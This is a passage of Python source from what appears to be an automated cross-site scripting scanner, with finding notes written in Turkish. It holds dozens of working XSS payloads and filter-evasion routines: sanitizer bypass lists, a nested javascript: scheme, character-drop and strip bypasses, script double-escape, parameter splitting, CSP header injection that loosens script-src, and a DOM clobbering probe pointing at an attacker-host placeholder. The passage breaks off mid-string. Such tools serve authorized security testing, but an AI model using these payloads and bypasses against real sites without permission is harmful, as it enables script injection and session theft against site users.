            t = goal[a:b]
            if t.startswith("<") and t.endswith(">") and not t.startswith("</"):
                add(goal[:b - 1] + " " + goal[b:])
                add(goal[:b - 1] + "//" + goal[b:])
                add(goal[:b - 1] + " x=" + goal[b:])
    m = _CLOSER_HEAD_RE.match(goal)
    if m and m.group(0).lower() not in echo.lower():
        for v in _closer_variants(goal):
            add(v)
    return out[:REPAIR_PER_GOAL]


def _variant_ok(txt, echo2, v, goal, ctx):
    if echo2 is None:
        return False
    if goal in echo2 and _payload_landed(txt, goal, ctx):
        return True
    if v not in echo2:
        return False
    m = _CLOSER_HEAD_RE.match(goal)
    if m:
        rest = goal[m.end():]
        return rest in echo2 and bool(re.match(r"(?i)</%s[^A-Za-z0-9>]?[^>]*>" % m.group(1),
                                               echo2))
    if ">" not in v[-3:] and v.startswith("<"):
        return True
    return _payload_landed(txt, v, ctx)


def _repair_mode(send, mk, pr):
    if pr is None or pr.get("mode") != "normal" or not pr.get("refs"):
        return None
    end = mk[::-1]
    ctxs = []
    for c in (pr.get("contexts") or []) or ["html"]:
        c = "html" if c in ("encoded", "none", "json_reflection") else c
        if c not in ctxs:
            ctxs.append(c)
    ctxs = ctxs[:3]
    plan = []
    for ctx in ctxs:
        goals = list(REPAIR_GOALS.get(ctx, ()))
        if ctx in ("rcdata", "style"):
            name = detect.enclosing_element(pr.get("body") or "", pr.get("marker") or mk)
            if name:
                goals = ["</%s><svg onload=alert(1)>" % name,
                         "</%s><img src=x onerror=alert(1)>" % name]
        for g in goals:
            if (ctx, g) not in plan:
                plan.append((ctx, g))
    working = []
    notes = []
    blocks = 0
    sent = 0
    last = None
    for ctx, goal in plan:
        if sent >= REPAIR_MAX or blocks >= REPAIR_BLOCKS or len(working) >= 2:
            break
        sent += 1
        r = send(mk + goal + end)
        if r is None:
            continue
        if _is_block(r):
            blocks += 1
            continue
        try:
            body = r.text or ""
        except Exception:
            continue
        echo = _echo(body, mk, end, goal)
        if echo is None or echo == goal:
            continue
        if any(h in echo.lower() for h in _ENC_HINT) and not any(h in goal.lower()
                                                                 for h in _ENC_HINT):
            continue
        for v in _repair_variants(goal, echo):
            if sent >= REPAIR_MAX or blocks >= REPAIR_BLOCKS:
                break
            sent += 1
            r2 = send(mk + v + end)
            if r2 is None:
                continue
            if _is_block(r2):
                blocks += 1
                continue
            try:
                txt = r2.text or ""
            except Exception:
                continue
            if _variant_ok(txt, _echo(txt, mk, end, v), v, goal, ctx):
                working.append(v)
                notes.append("%s -> %s" % (goal[:40], echo[:40]))
                last = (r2.status_code, txt, ctx)
                break
    if not working:
        return None
    return {"working": working, "status": last[0], "body": last[1], "ctx": last[2],
            "repair": notes}


def _pair_mode(client, url, cands):
    names = [n for n, _ in cands]
    for a in names:
        for b in names:
            if a == b:
                continue
            for tail in (";alert(1)//", "-alert(1)//", "+alert(1)//"):
                target = params.set_param(params.set_param(url, a, "\\"), b, tail)
                try:
                    r = client.get(target)
                except Exception:
                    r = None
                if r is None or _is_block(r):
                    break
                try:
                    body = r.text or ""
                except Exception:
                    break
                if detect.payload_lands(body, tail, "script"):
                    f = _finding("GET", params.set_param(url, a, "\\"), b,
                                 _synthetic_refs(["script"]), {"\\": True}, [tail],
                                 r.status_code, body, tail)
                    f["how"] = "pair-backslash"
                    f["companion"] = {a: "\\"}
                    f["note"] = ("iki parametre birlikte: %s sonundaki ters bolu kapanis "
                                 "tirnagini yutuyor, %s degeri kod olarak calisiyor" % (a, b))
                    return f
    return None


SPLIT_MAX = 4


def _split_pair(client, url, names):
    names = list(names)[:2]
    if len(names) < 2:
        return None
    sent = 0
    for q in ("'", '"'):
        head = "<svg/onload=%s/*" % q
        tail = "*/alert(1)%s>" % q
        land = re.compile(re.escape(head) + r"(?:(?!\*/)[^%s]){0,400}?" % q + re.escape(tail))
        for a, b in ((names[0], names[1]), (names[1], names[0])):
            if sent >= SPLIT_MAX or _STOP.is_set():
                return None
            sent += 1
            base = params.set_param(url, a, head)
            try:
                r = client.get(params.set_param(base, b, tail))
            except Exception:
                r = None
            if r is None or _is_block(r):
                continue
            try:
                body = r.text or ""
            except Exception:
                continue
            if land.search(body):
                f = _finding("GET", base, b, _synthetic_refs(["html"]),
                             {c: True for c in "<>/" + q}, [tail], r.status_code, body, tail)
                f["how"] = "pair-split"
                f["companion"] = {a: head}
                f["note"] = ("iki parametre birlikte: degerler tek basina yuk tasiyamiyor "
                             "(kisaltiliyor ya da suzuluyor); etiket %s icinde aciliyor, aradaki "
                             "metin JS yorumuna aliniyor, %s kapatip calistiriyor" % (a, b))
                return f
    return None


CSP_INJECT = (";script-src 'unsafe-inline' 'unsafe-eval' * data: blob:"
              ";script-src-elem 'unsafe-inline' * data: blob:"
              ";script-src-attr 'unsafe-inline'")
CSP_HEADERS = ("content-security-policy",)


def _csp_of(resp):
    out = []
    try:
        for k, v in resp.headers.items():
            if k.lower() in CSP_HEADERS:
                out.append(str(v))
    except Exception:
        pass
    return ", ".join(out)


def _csp_pair(client, url, findings):
    names = [n for n in params.injectable(url) if not n.startswith(";")]
    targets = [f for f in findings if (f.get("method") or "GET") == "GET"
               and not f.get("companion") and f.get("url") == url]
    if len(names) < 2 or not targets:
        return []
    marks = {n: payloads.marker() for n in names}
    probe = url
    for n in names:
        probe = params.set_param(probe, n, _orig_value(url, n) + marks[n])
    try:
        r = client.get(probe)
    except Exception:
        return []
    if r is None or _is_block(r):
        return []
    csp = _csp_of(r)
    hit = [n for n in names if marks[n] in csp]
    out = []
    for c in hit[:2]:
        value = _orig_value(url, c) + CSP_INJECT
        url2 = params.set_param(url, c, value)
        try:
            r2 = client.get(url2)
        except Exception:
            continue
        if r2 is None or _is_block(r2) or "script-src-elem 'unsafe-inline'" not in _csp_of(r2):
            continue
        for f in targets:
            if f.get("param") == c:
                continue
            f2 = dict(f)
            f2["url"] = url2
            f2["companion"] = {c: value}
            f2["how"] = (f.get("how") or "raw-injection") + "+csp-inject"
            f2["note"] = ((f.get("note") + "; ") if f.get("note") else "") + \
                ("%s degeri Content-Security-Policy basligina giriyor; noktali virgulle "
                 "script-src-elem eklenince ilke gevsiyor" % c)
            out.append(f2)
        break
    return out


def _orig_value(url, name):
    try:
        for k, v in parse_qsl(urlsplit(url).query, keep_blank_values=True):
            if k == name:
                return v
    except Exception:
        pass
    return ""


def _strip_mode(send, mk, pr):
    if pr is None or pr.get("mode") != "normal" or not pr.get("refs"):
        return None
    if not (pr.get("char_map") or {}).get("<", False):
        return None
    end = mk[::-1]
    r = send(mk + "|" + "|".join(STRIP_TOKENS) + "|" + end)
    if r is None or _is_block(r):
        return None
    try:
        body = r.text or ""
    except Exception:
        return None
    a = body.find(mk + "|")
    b = body.find(end, a + 1) if a >= 0 else -1
    if a < 0 or b < 0:
        return None
    seg = body[a + len(mk) + 1:b].lower()
    gone = [t for t in STRIP_TOKENS if t not in seg]
    if "alert(" in gone and "alert" not in gone:
        gone = [t for t in gone if t != "alert("] + ["alert("]
    if not gone or len(gone) == len(STRIP_TOKENS):
        return None
    working = []
    blocks = 0
    sent = 0
    last = (r.status_code, body)
    plan = [(base, _strip_variants(base, gone)) for base in STRIP_BASES]
    done = set()
    for rank in range(8):
        for base, vs in plan:
            if base in done or rank >= len(vs) or sent >= STRIP_MAX or blocks >= STRIP_BLOCKS:
                continue
            sent += 1
            pr2 = send(vs[rank])
            if pr2 is None:
                continue
            if _is_block(pr2):
                blocks += 1
                continue
            try:
                txt = pr2.text or ""
            except Exception:
                continue
            if _tag_landed(txt, base) and detect.payload_lands(txt, base, "html"):
                working.append(vs[rank])
                done.add(base)
                last = (pr2.status_code, txt)
    if not working:
        return None
    return {"working": working, "status": last[0], "body": last[1], "gone": gone}


DROP_CHARS = "_-.~|^!*;,:$@+\t\n\x00"
DROP_BASES = ("<script>alert(1)</script>", "<img src=x onerror=alert(1)>",
              "<svg onload=alert(1)>", "<details open ontoggle=alert(1)>")
DROP_SENDS = 8
DROP_BLOCKS = 5
SCHEME_ATTR_RE = re.compile(
    r"""(?:href|src|action|formaction|data|xlink:href)\s*=\s*["']?\s*javascript:alert\(1\)""",
    re.I)


def _dropchar_mode(send, mk, pr):
    if pr is None or pr.get("mode") != "normal" or not pr.get("refs"):
        return None
    letters = "abcdefghijklmnopqrstuvwxyz"
    end = mk[::-1]
    probe = "0".join(letters[i] + c + letters[i] for i, c in enumerate(DROP_CHARS))
    r = send(mk + probe + end)
    if r is None or _is_block(r):
        return None
    try:
        body = r.text or ""
    except Exception:
        return None
    a = body.find(mk)
    b = body.find(end, a + 1) if a >= 0 else -1
    if a < 0 or b < 0:
        return None
    seg = body[a + len(mk):b]
    gone = [c for i, c in enumerate(DROP_CHARS)
            if letters[i] * 2 in seg and letters[i] + c + letters[i] not in seg]
    if not gone or len(gone) > len(DROP_CHARS) // 2:
        return None
    ctxs = pr.get("contexts") or ()
    cm = pr.get("char_map") or {}
    pre = ""
    if ctxs and "html" not in ctxs:
        pre = '">' if cm.get('"') else ("'>" if cm.get("'") else "")
    working = []
    sent = 0
    blocks = 0
    last = (r.status_code, body)
    for base in DROP_BASES:
        for keep_call, edge in ((True, False), (True, True), (False, True)):
            if sent >= DROP_SENDS or blocks >= DROP_BLOCKS or len(working) >= 2:
                break
            v = pre + transport.drop_insert(base, gone[0], keep_call, edge)
            sent += 1
            pr2 = send(v)
            if pr2 is None:
                continue
            if _is_block(pr2):
                blocks += 1
                continue
            try:
                txt = pr2.text or ""
            except Exception:
                continue
            if _tag_landed(txt, base) and detect.payload_lands(txt, base, "html"):
                working.append(v)
                last = (pr2.status_code, txt)
                break
    if not working:
        return None
    return {"working": working, "status": last[0], "body": last[1], "dropchar": gone[0]}


def _scheme_mode(send, mk, pr):
    if pr is None or pr.get("mode") != "normal" or "uri" not in (pr.get("contexts") or ()):
        return None
    once = _nest("javascript:")
    for v in (once + "alert(1)", _nest("javascript:", once) + "alert(1)"):
        r = send(v)
        if r is None or _is_block(r):
            continue
        try:
            txt = r.text or ""
        except Exception:
            continue
        if SCHEME_ATTR_RE.search(txt):
            return {"working": [v], "status": r.status_code, "body": txt, "ctx": "uri",
                    "gone": ["javascript:"]}
    return None


JSURI_ATTR_RE = re.compile(
    r"""\b(?:href|src|action|formaction|data)\s*=\s*(?:"([^"]*)"|'([^']*)')""", re.I)
JSURI_MAX = 6


def _jsuri_values(body):
    out = []
    for m in JSURI_ATTR_RE.finditer(body or ""):
        raw = m.group(1) if m.group(1) is not None else m.group(2)
        val = html_mod.unescape(raw or "").strip()
        if val.lower().startswith("javascript:"):
            out.append(val[len("javascript:"):])
    return out


JS_PAIRS = {")": "(", "]": "[", "}": "{"}
JS_CLOSE = {"(": ")", "[": "]", "{": "}"}


def _js_scan(code):
    stack = []
    q = None
    esc = False
    i = 0
    n = len(code)
    while i < n:
        ch = code[i]
        if q is not None:
            if esc:
                esc = False
            elif ch == "\\":
                esc = True
            elif ch == q:
                q = None
            i += 1
            continue
        if ch in "'\"`":
            q = ch
        elif ch == "/" and code[i + 1:i + 2] == "/":
            j = code.find("\n", i)
            if j < 0:
                break
            i = j
            continue
        elif ch == "/" and code[i + 1:i + 2] == "*":
            j = code.find("*/", i + 2)
            if j < 0:
                break
            i = j + 2
            continue
        elif ch in "([{":
            stack.append(ch)
        elif ch in ")]}":
            if stack and stack[-1] == JS_PAIRS[ch]:
                stack.pop()
        i += 1
    return stack, q, esc


def _js_quote_state(code):
    _, q, esc = _js_scan(code)
    return q, esc


SCRIPT_BLOCK_RE = re.compile(r"<script\b[^>]*>(.*?)</script", re.I | re.S)
CLOSER_TAIL = ";alert(1)//"
CLOSER_MAX = 4


def _script_closers(send, pr, working):
    mk = pr.get("marker")
    body = pr.get("body") or ""
    if not mk or mk not in body:
        return []
    forms = []
    quotes = []
    for m in SCRIPT_BLOCK_RE.finditer(body):
        block = m.group(1)
        i = block.find(mk)
        if i < 0:
            continue
        stack, q, _ = _js_scan(block[:i])
        if q is None or not stack:
            continue
        run = []
        for b in reversed(stack):
            if b == "{":
                break
            run.append(JS_CLOSE[b])
        full = [JS_CLOSE[b] for b in reversed(stack)]
        for c in ("".join(run), "".join(full)):
            if c and (q, c) not in forms:
                forms.append((q, c))
        if q not in quotes:
            quotes.append(q)
    if not forms:
        return []
    breaks = []
    for p in working:
        for q in quotes:
            i = p.find(q)
            if i < 0 or i > 2:
                continue
            b = (q, p[:i + 1])
            if b not in breaks:
                breaks.append(b)
    out = []
    sent = 0
    for q, brk in breaks[:2]:
        for fq, closer in forms:
            if fq != q or sent >= CLOSER_MAX:
                continue
            v = brk + closer + CLOSER_TAIL
            if v in working or v in out:
                continue
            sent += 1
            r = send(v)
            if r is None or _is_block(r):
                continue
            try:
                txt = r.text or ""
            except Exception:
                continue
            if any(q + closer + CLOSER_TAIL in b.group(1)
                   for b in SCRIPT_BLOCK_RE.finditer(txt)):
                out.append(v)
    return out


def _jsuri_mode(send, mk, pr):
    if pr is None or pr.get("mode") != "normal":
        return None
    quotes = []
    for code in _jsuri_values(pr.get("body") or ""):
        dec = unquote(code)
        i = dec.find(mk)
        if i < 0:
            continue
        q = _js_quote_state(dec[:i])[0]
        if q not in quotes:
            quotes.append(q)
    if not quotes:
        return None
    cands = []
    for q in quotes:
        if q is None:
            cands += ["alert(1)", "1);alert(1)//", "1;alert(1)//"]
        else:
            e = "%%%02X" % ord(q)
            cands += [e + "-alert(1)-" + e, e + ");alert(1)//", e + ";alert(1)//",
                      e + "-alert%281%29-" + e]
    for v in cands[:JSURI_MAX]:
        r = send(v)
        if r is None or _is_block(r):
            continue
        try:
            txt = r.text or ""
        except Exception:
            continue
        want = unquote(v)
        for code in _jsuri_values(txt):
            if v not in code:
                continue
            dec = unquote(code)
            j = dec.find(want)
            if j < 0:
                continue
            q, esc = _js_quote_state(dec[:j])
            if esc:
                continue
            if want[0] in "'\"`":
                if q != want[0]:
                    continue
            elif q is not None:
                continue
            return {"working": [v], "status": r.status_code, "body": txt, "ctx": "uri",
                    "jsuri": True}
    return None


DBLESC = "<!--<script></script></script><script>alert(1)</script>"


def _dblesc_mode(send, mk, pr):
    if pr is None or pr.get("mode") != "normal" or "script" not in (pr.get("contexts") or ()):
        return None
    cm = pr.get("char_map") or {}
    if not (cm.get("<") and cm.get(">")) or (pr.get("body") or "").count(mk) < 2:
        return None
    r = send(DBLESC)
    if r is None or _is_block(r):
        return None
    try:
        txt = r.text or ""
    except Exception:
        return None
    low = txt.lower()
    a = low.find("<!--<script>")
    if a < 0 or low.rfind("<script", 0, a) <= low.rfind("</script", 0, a):
        return None
    if low.find(DBLESC[12:], a + 12) < 0:
        return None
    return {"working": [DBLESC], "status": r.status_code, "body": txt, "ctx": "script",
            "dblesc": True}


def _late_modes(send, mk, pr):
    if pr is None:
        return None
    ct = (pr.get("ctfull") or pr.get("ctype") or "").lower()
    if ct and not any(x in ct for x in ("html", "xml", "svg")):
        return None
    return _scheme_mode(send, mk, pr) or _jsuri_mode(send, mk, pr) \
        or _dblesc_mode(send, mk, pr) or _dropchar_mode(send, mk, pr)


SANITIZER_PROBE = '<b>%s</b><a href="/%s">%s</a>'
SANITIZER_BLOCKS = 3
SANITIZER_SET = (
    '<a href=javascript:alert(1)>x</a>',
    '<a href="javascript:alert(1)">x</a>',
    '<img src=x onerror=alert(1)>',
    '<svg onload=alert(1)>',
    '<details open ontoggle=alert(1)>x</details>',
    '<b onclick=alert(1)>x</b>',
    '<a href="&#106;avascript:alert(1)">x</a>',
    '<a href="jav&#x09;ascript:alert(1)">x</a>',
    '<a href=" javascript:alert(1)">x</a>',
    '<iframe src=javascript:alert(1)></iframe>',
    '<form action=javascript:alert(1)><button>x</button></form>',
    '<math><a xlink:href=javascript:alert(1)>x</a></math>',
    '<svg><a xlink:href=javascript:alert(1)><text x=10 y=20>x</text></a></svg>',
    '<img src=x onerror=alert(1)//',
    '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
    '<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"></iframe>',
    '<iframe srcdoc="<img src=x onerror=alert(1)>"></iframe>',
    '<object data=javascript:alert(1)></object>',
    '<embed src=javascript:alert(1)>',
    '<form><button formaction=javascript:alert(1)>x</button></form>',
    '<svg><animate onbegin=alert(1) attributeName=x dur=1s>',
    '<svg><set onbegin=alert(1) attributeName=x to=1>',
    '<video><source onerror=alert(1)></video>',
    '<input autofocus onfocus=alert(1)>',
    '<marquee onstart=alert(1)>x</marquee>',
    '<a href="data:text/html,<script>alert(1)</script>">x</a>',
    '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
    '<svg><a><animate attributeName="href" values="javascript:alert(1)"></animate>'
    '<text x="20" y="30">XSS</text></a></svg>',
    '<svg><a><set attributeName="href" to="javascript:alert(1)"></set>'
    '<text x="20" y="30">XSS</text></a></svg>',
    '<style><p title="</style><img src=x onerror=alert(1)>">',
    '<iframe><p title="</iframe><img src=x onerror=alert(1)>">',
    '<noembed><p title="</noembed><img src=x onerror=alert(1)>">',
    '<xmp><p title="</xmp><img src=x onerror=alert(1)>">',
    '<textarea><p title="</textarea><img src=x onerror=alert(1)>">',
    '<title><p title="</title><img src=x onerror=alert(1)>">',
)


def _sanitizer_mode(send, mk, pr):
    if pr is None or pr.get("mode") != "normal" or not pr.get("refs"):
        return None
    if (pr.get("char_map") or {}).get("<", False):
        return None
    r = send(SANITIZER_PROBE % (mk, mk, mk))
    if r is None or _is_block(r):
        return None
    try:
        body = r.text or ""
    except Exception:
        return None
    low = body.lower()
    if ("<b>%s</b>" % mk) not in low and ('href="/%s"' % mk) not in low \
            and ("href=/%s" % mk) not in low:
        return None
    working = []
    blocks = 0
    last = (r.status_code, body)
    for p in SANITIZER_SET:
        pr2 = send(p)
        if pr2 is None:
            continue
        if _is_block(pr2):
            blocks += 1
            if blocks >= SANITIZER_BLOCKS:
                break
            continue
        try:
            txt = pr2.text or ""
        except Exception:
            continue
        ct = _ctype(pr2)
        if ct and not ("html" in ct or "svg" in ct or "xml" in ct):
            continue
        if _tag_landed(txt, p):
            working.append(p)
            last = (pr2.status_code, txt)
    if not working:
        return None
    return {"working": working, "status": last[0], "body": last[1], "probes": True,
            "sanitizer": True}


def _clobber_probe(send, mk, pr):
    if pr is None or pr.get("mode") != "normal" or not pr.get("reachable"):
        return None
    a, b = mk + "a", mk + "b"
    u = "https://%s/%s" % (domtaint.ATTACKER_HOST, mk)
    r = send('%s<a id="%s" name="%s" href="%s">x</a><img name="%s" src="%s">'
             % (mk, a, b, u, b, u))
    if r is None or _is_block(r):
        return None
    try:
        body = r.text or ""
    except Exception:
        return None
    m = re.search(r"<[a-z][a-z0-9]*(?:\s+[^\s\"'<>=/]+(?:\s*=\s*(?:\"[^\"]*\"|'[^']*'"
                  r"|[^\s\"'<>]+))?)*?\s+(?:id|name)\s*=\s*[\"']?(?:"
                  + re.escape(a) + "|" + re.escape(b) + ")", body, re.IGNORECASE)
    if not m or detect.enclosing_element(body, a) or detect.enclosing_element(body, b):
        return None
    end = body.find(">", m.start())
    tag = body[m.start():end + 1 if end >= 0 else m.start() + 400]
    flags = {
        "name": bool(re.search(r"\bname\s*=\s*[\"']?" + re.escape(b), tag, re.IGNORECASE)),
        "href": domtaint.ATTACKER_HOST in tag,
        "img": bool(re.search(r"<img\b[^<>]*\bname\s*=\s*[\"']?" + re.escape(b), body,
                              re.IGNORECASE)),
    }
    return {"status": r.status_code, "body": body, "flags": flags}


def _clobber_finding(method, url, param, mk, cl):
    cm = {c: False for c in detect.PROBE_TAIL}
    f = _finding(method, url, param, _synthetic_refs(["html"]), cm, [], cl["status"],
                 cl["body"], mk)
    f["how"] = "sanitized-html"
    f["probe"] = "clobber"
    f["clobber"] = cl["flags"]
    f["severity"] = "low"
    f["payload"] = '<a id=x name=y href=//%s/>' % domtaint.ATTACKER_HOST
    f["note"] = ("temizleyici betik calistiran her seyi siliyor ama id ve name "
                 "ozniteliklerini birakiyor; sayfa betikleri bu adlarla genel degisken "
                 "okuyorsa DOM ezme ile calistirma mumkun")
    return f


def _tag_finding(url, param, mk, tm, method="GET"):
    cm = {c: True for c in detect.PROBE_TAIL}
    f = _finding(method, url, param, _synthetic_refs([tm.get("ctx") or "html"]), cm,
                 tm["working"], tm["status"], tm["body"], tm["working"][0])
    f["how"] = "tag-probe"
    f["probe"] = "tag"
    f["note"] = "duz isaret yansimadi; etiket bicimli girdi yansidi"
    if tm.get("repair"):
        f["probe"] = "repair"
        f["how"] = "filter-repair"
        f["note"] = ("suzgec yuku degistiriyor (%s); degisiklige gore onarilan yuk "
                     "calisir halde gecti" % "; ".join(tm["repair"][:3]))
    if tm.get("gone"):
        f["probe"] = "strip"
        f["how"] = "strip-bypass"
        f["note"] = ("suzgec su parcalari tek geciste siliyor: %s; ic ice yazilan yuk "
                     "silindikten sonra calisir halde kaldi" % ", ".join(tm["gone"][:8]))
    if tm.get("dropchar"):
        f["probe"] = "dropchar"
        f["how"] = "char-drop-bypass"
        f["drop_char"] = tm["dropchar"]
        f["note"] = ("suzgec denetimden SONRA %r karakterini siliyor; anahtar sozcuklerin "
                     "icine bu karakter konunca denetim tanimiyor, silinince yuk calisir "
                     "halde kaliyor" % tm["dropchar"])
    if tm.get("dblesc"):
        f["probe"] = "dblesc"
        f["how"] = "script-double-escape"
        f["note"] = ("deger hem betik blogunun icine hem de sayfanin ilerisine yaziliyor; "
                     "<!--<script> betik ayristiricisini cift kacis durumuna sokar, blok kendi "
                     "kapanisinda bitmez ve ikinci yansimadaki </script> ardindan yazilan "
                     "betik calisir")
    if tm.get("jsuri"):
        f["probe"] = "jsuri"
        f["how"] = "js-uri-decode"
        f["note"] = ("deger bir javascript: adresinin icine yaziliyor; tarayici bu adresi "
                     "calistirmadan once yuzde kodlarini cozdugu icin yuzde kodlu tirnak "
                     "sunucunun kacisini atlatir; baglantiya tiklama gerekir")
    if tm.get("sanitizer"):
        f["probe"] = "sanitizer"
        f["note"] = ("temizleyici bazi etiketlere izin veriyor; tehlikeli oznitelik "
                     "ya da adres semasi suzulmeden gecti")
    return f


class _Recoded:
    def __init__(self, resp, codec):
        self._resp = resp
        try:
            self.text = resp.content.decode(codec, "replace")
        except Exception:
            self.text = resp.text

    def __getattr__(self, name):
        return getattr(self._resp, name)


def _recode(send, codec):
    def inner(p):
        r = send(p)
        return r if r is None else _Recoded(r, codec)
    return inner


def _weak(f):
    return f is None or not f.get("working_payloads") \
        or f.get("context") in NON_EXECUTABLE_CONTEXTS


def _transport_pass(client, url, name, pr, payloads_list, evade, orig_blocked,
                    mk_send=None, method="GET", orig=None, form=False, drops=None):
    if pr is None:
        return None
    if drops is not None and drops.get("n", 0) >= DROP_MAX:
        return None
    if orig is None:
        orig = transport.original(url, name)
    mode = pr.get("mode")
    reflected = mode == "normal" and bool(pr.get("refs"))
    cm = pr.get("char_map") or {}
    specs = list(transport.value_specs(orig))
    if (mode == "dead" and pr.get("why") == "yansima-yok") or (mode == "normal"
                                                                and not pr.get("refs")):
        specs += transport.keep_specs(orig)
        specs += transport.format_specs(orig, pr.get("status"))
    if (reflected or (mode == "normal" and pr.get("reachable"))) \
            and not all(cm.get(c) for c in "<\"'"):
        specs += transport.char_specs(pr.get("ctfull") or "", pr.get("body") or "")
    walled = mode == "waf" or bool(pr.get("waf_split")) \
        or bool(drops is not None and drops.get("blk", 0))
    if walled or ((reflected or (mode == "normal" and pr.get("reachable")))
                  and not cm.get("<")):
        pads = transport.pad_specs(post=(method != "GET"), walled=walled)
        specs = (pads + specs) if walled else (specs + pads)
    if form:
        specs = transport.form_specs(specs)
    fallback = None
    blk0 = drops.get("blk", 0) if drops is not None else 0
    for spec in specs[:TRANSPORT_MAX]:
        if drops is not None and (drops.get("blk", 0) >= BLOCK_MAX
                                  or drops.get("blk", 0) - blk0 >= TRANSPORT_BLOCK_MAX
                                  or drops.get("n", 0) >= DROP_MAX):
            break
        mk2 = payloads.marker()
        if mk_send is not None:
            tsend = mk_send(spec)
        else:
            def tsend(p, _s=spec):
                try:
                    return client.get(transport.target(url, name, p, _s))
                except Exception:
                    return None
        if spec["k"] == "jis":
            tsend = _recode(tsend, "iso2022_jp")
        tsend = _drop_guard(tsend, drops)
        if drops is not None and blk0 >= TRANSPORT_GATE:
            gate = tsend(mk2 + WAF_GATE)
            if gate is None or _is_block(gate, drops.get("base")):
                continue
        pr2 = _probe_reflection(tsend, mk2, False, allow_shape=False,
                                orig_blocked=orig_blocked)
        if pr2 is None or pr2.get("mode") == "dead":
            continue
        if reflected and spec["k"] in ("url", "wide", "mb", "jis"):
            cm2 = pr2.get("char_map") or {}
            if not any(cm2.get(c) and not cm.get(c) for c in "<>\"'"):
                continue
        f2 = _build_finding(pr2, method, url, name, mk2, payloads_list, tsend, client,
                            evade, False)
        if f2 is None:
            continue
        f2["transport"] = spec
        f2["note"] = ((f2.get("note") + "; ") if f2.get("note") else "") + \
            transport.label(spec)
        if not _weak(f2):
            f2["how"] = (f2.get("how") or "raw-injection") + "+" + spec["k"]
            return f2
        if fallback is None and spec["k"] in ("b64", "struct", "keep"):
            fallback = f2
    return fallback


def _field_default(name, values):
    if values and values.get(name):
        return values[name]
    return "1"


SUBSCRIPT_RE = re.compile(r"<script\b[^>]*?\bsrc\s*=\s*(?:\"([^\"]*)\"|'([^']*)'|([^\s>]+))",
                          re.I)
SUBSCRIPT_MAX = 2


class _ScriptBody:
    def __init__(self, resp, text):
        self._resp = resp
        self.text = "<html><body><script>%s</script></body></html>" % text
        self.status_code = getattr(resp, "status_code", 200)
        self.headers = {"Content-Type": "text/html; charset=utf-8"}

    def __getattr__(self, name):
        return getattr(self._resp, name)


def _script_srcs(page_url, body, needle):
    out = []
    origin = _origin(page_url)
    for m in SUBSCRIPT_RE.finditer(body or ""):
        raw = html_mod.unescape(m.group(1) or m.group(2) or m.group(3) or "")
        if not raw or needle not in unquote(raw):
            continue
        full = urljoin(page_url, raw)
        if _origin(full) != origin or full in out:
            continue
        out.append(full)
    return out


def _subscript_pass(client, url, name, send, payloads_list, evade, recall):
    mk0 = payloads.marker()
    first = send(mk0)
    try:
        srcs = _script_srcs(url, first.text, mk0) if first is not None else []
    except Exception:
        srcs = []
    for src in srcs[:SUBSCRIPT_MAX]:
        path = urlsplit(src).path
        mk = payloads.marker()

        def send2(p, _path=path):
            page = send(p)
            if page is None:
                return None
            try:
                body = page.text
            except Exception:
                return None
            cands = [u for u in SUBSCRIPT_RE.finditer(body or "")]
            for m in cands:
                raw = html_mod.unescape(m.group(1) or m.group(2) or m.group(3) or "")
                full = urljoin(url, raw)
                if urlsplit(full).path != _path or _origin(full) != _origin(url):
                    continue
                try:
                    js = client.get(full)
                except Exception:
                    return None
                try:
                    return _ScriptBody(js, js.text or "")
                except Exception:
                    return None
            return None

        pr = _probe_reflection(send2, mk, recall)
        f = _build_finding(pr, "GET", url, name, mk, payloads_list, send2, client, evade,
                           recall)
        if f is not None:
            f["via_script"] = src.split("?")[0]
            f["note"] = ((f.get("note") + "; ") if f.get("note") else "") + \
                "deger sayfanin yukledigi betik dosyasinda (%s) ham basiliyor" % path
            return f
    return None


HEADER_CRLF = True
HEADER_CRLF_PARAMS = 2
UNMASK = True
UNMASK_MAX = 2
FORMAT_WORDS = ("json", "xml", "txt", "text", "plain", "csv", "raw", "jsonp")


def _note_side(side, name, mk, r):
    try:
        hist = list(getattr(r, "history", None) or [])
        first = hist[0] if hist else r
        ct = first.headers.get("Content-Type", "") or ""
        fresh = name not in side["seen"]
        if mk in ct:
            if fresh:
                side["csgate" if re.search(r"charset\s*=[^;]*" + re.escape(mk), ct, re.I)
                     else "ctgate"].append(name)
        elif side.get("ctype") is None:
            side["ctype"] = ct
        if not fresh:
            return
        side["seen"].add(name)
        if any(mk in str(v) for v in first.headers.values()):
            side["hdr"].append(name)
        if hist and mk in (hist[0].text or ""):
            side["hop"][name] = hist[0].headers.get("Location", "") or ""
    except Exception:
        pass


def _unmask_pass(client, url, side, findings, payloads_list, evade, orig_blocked):
    names = [n for n in params.injectable(url) if not n.startswith(";")]
    if len(names) < 2:
        return []
    done = {f.get("param") for f in findings if f.get("working_payloads")}
    alts = []
    for n, loc in side["hop"].items():
        if n in done or not loc:
            continue
        for g in names:
            v = unquote(_orig_value(url, g) or "")
            if g != n and v and (v == loc or v in loc):
                alts.append((params.set_param(url, g, ""), [n], "redirect", g))
                break
    ct = (side.get("ctype") or "").lower()
    for g in names:
        v = unquote(_orig_value(url, g) or "").strip().lower()
        new = ""
        if g in side["ctgate"] or ("/" in v and v in ct and "html" not in ct):
            new = "text/html"
        elif v in FORMAT_WORDS and ct and "html" not in ct:
            new = "html"
        rest = [x for x in names if x != g]
        if new and new != v and rest:
            alts.append((params.set_param(url, g, new), rest, "ctype", g))
        if rest and v not in transport.JIS_CHARSETS and (
                g in side["csgate"] or (v and v == transport.charset_of(ct))):
            alts.append((params.set_param(url, g, transport.JIS_CHARSETS[0]), rest,
                         "charset", g))
    out = []
    for alt, rest, kind, gate in alts[:UNMASK_MAX]:
        if _STOP.is_set():
            break
        try:
            r = client.get(alt)
        except Exception:
            continue
        if r is None or _is_block(r):
            continue
        if kind == "redirect":
            if getattr(r, "history", None) or (r.headers.get("Location") or "").strip():
                continue
        elif "html" not in (r.headers.get("Content-Type") or "").lower():
            continue
        if kind == "charset" and transport.charset_of(
                r.headers.get("Content-Type") or "") not in transport.JIS_CHARSETS:
            continue
        fs, _ = scan_url(client, alt, payloads_list, None, evade, False,
                         orig_blocked=orig_blocked, only=rest)
        if kind == "charset":
            fs = [f for f in fs if (f.get("transport") or {}).get("k") == "jis"]
        for f in fs:
            f["unmasked"] = {"kind": kind, "param": gate}
            add = ("yonlendirme govdesi: %s bos birakilinca Location bos kaliyor, tarayici "
